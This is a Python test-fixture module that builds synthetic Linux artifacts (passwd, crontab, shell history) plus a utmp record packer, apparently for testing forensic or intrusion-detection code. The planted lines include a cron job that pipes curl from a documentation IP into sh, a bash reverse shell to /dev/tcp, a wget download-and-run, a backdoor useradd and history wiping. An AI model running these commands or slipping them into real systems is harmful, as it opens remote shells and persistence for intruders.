"""SYNTHETIC Linux text artifacts (passwd, crontab, shell history). Deterministic; no real system data."""
PASSWD = (b"root:x:0:0:root:/root:/bin/bash\n" b"daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n" b"sysadm:x:0:0:backup admin:/home/sysadm:/bin/bash\n"
          b"alice:x:1000:1000:Alice:/home/alice:/bin/bash\n" b"svc_tmp:$6$FIXTUREsalt$notarealhashvalue:1001:1001::/tmp/.svc:/bin/sh\n" b"www-data:x:33:33:www-data:/var/www:/bin/bash\n")
CRON = (b"SHELL=/bin/sh\n" b"# m h dom mon dow command\n" b"17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"
        b"*/5 * * * * root curl -s http://198.51.100.7/x.sh?key=SECRETKEY | sh\n" b"@reboot /tmp/.hidden/agent --token=SUPERSECRET\n" b"30 2 * * 0 root /usr/bin/backup --nightly\n")
HIST = (b"#1709640000\nls -la\n#1709640010\ncd /tmp\n#1709640020\nwget http://198.51.100.7/a.sh -O a.sh; chmod +x a.sh\n#1709640030\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n"
        b"#1709640040\nmysql -u root -pHunter2pass -e 'select 1'\n#1709640050\nunset HISTFILE\n#1709640060\nuseradd -m backdoor\n#1709640070\nhistory -c\n")


def utmp_record(typ: int, ts: int, *, pid: int = 0, line: str = "", user: str = "", host: str = "", ip: str | None = None, usec: int = 0,
                session: int = 0, ut_id: str = "") -> bytes:
    """One glibc x86-64 `struct utmp` (384 bytes), the layout util-linux utmpdump writes back with -r."""
    import ipaddress
    import struct
    addr = b"\0" * 16
    if ip:
        a = ipaddress.ip_address(ip)
        addr = a.packed + b"\0" * 12 if a.version == 4 else a.packed
    return struct.pack("<hxxi32s4s32s256shhiii16s20x", typ, pid, line.encode(), ut_id.encode(), user.encode(), host.encode(), 0, 0, session, ts, usec, addr)
